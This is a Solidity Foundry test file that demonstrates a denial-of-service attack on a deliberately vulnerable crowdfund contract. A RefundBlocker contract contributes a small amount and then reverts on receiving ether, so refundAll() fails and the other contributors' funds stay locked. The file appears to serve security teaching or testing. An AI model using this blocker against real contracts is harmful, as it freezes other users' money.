// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test} from "forge-std/Test.sol";
import {VulnerableCrowdfund} from "../src/vulnerable/VulnerableCrowdfund.sol";

contract RefundBlocker {
    function attack(address crowdfund) external payable {
        VulnerableCrowdfund(crowdfund).contribute{value: msg.value}();
    }

    receive() external payable {
        revert("no refunds, thanks");
    }
}

contract CrowdfundAttackTest is Test {
    address creator;
    address alice;
    address bob;
    address mallory;

    function setUp() public {
        creator = makeAddr("creator");
        alice = makeAddr("alice");
        bob = makeAddr("bob");
        mallory = makeAddr("mallory");

        deal(alice, 10 ether);
        deal(bob, 10 ether);
        deal(mallory, 1 ether);
    }

    function test_AttackWorksOnVulnerableCrowdfund() public {
        vm.prank(creator);
        VulnerableCrowdfund crowdfund = new VulnerableCrowdfund(10 ether, 7 days);

        vm.prank(alice);
        crowdfund.contribute{value: 3 ether}();
        vm.prank(bob);
        crowdfund.contribute{value: 4 ether}();

        RefundBlocker blocker = new RefundBlocker();
        vm.prank(mallory);
        blocker.attack{value: 0.01 ether}(address(crowdfund));

        vm.warp(block.timestamp + 7 days);

        vm.expectRevert("refund failed");
        crowdfund.refundAll();

        vm.prank(creator);
        vm.expectRevert("goal not reached");
        crowdfund.claimFunds();

        assertEq(address(crowdfund).balance, 7.01 ether, "funds are stuck in the crowdfund");
        assertEq(alice.balance, 7 ether, "alice was not refunded");
        assertEq(bob.balance, 6 ether, "bob was not refunded");
    }
}
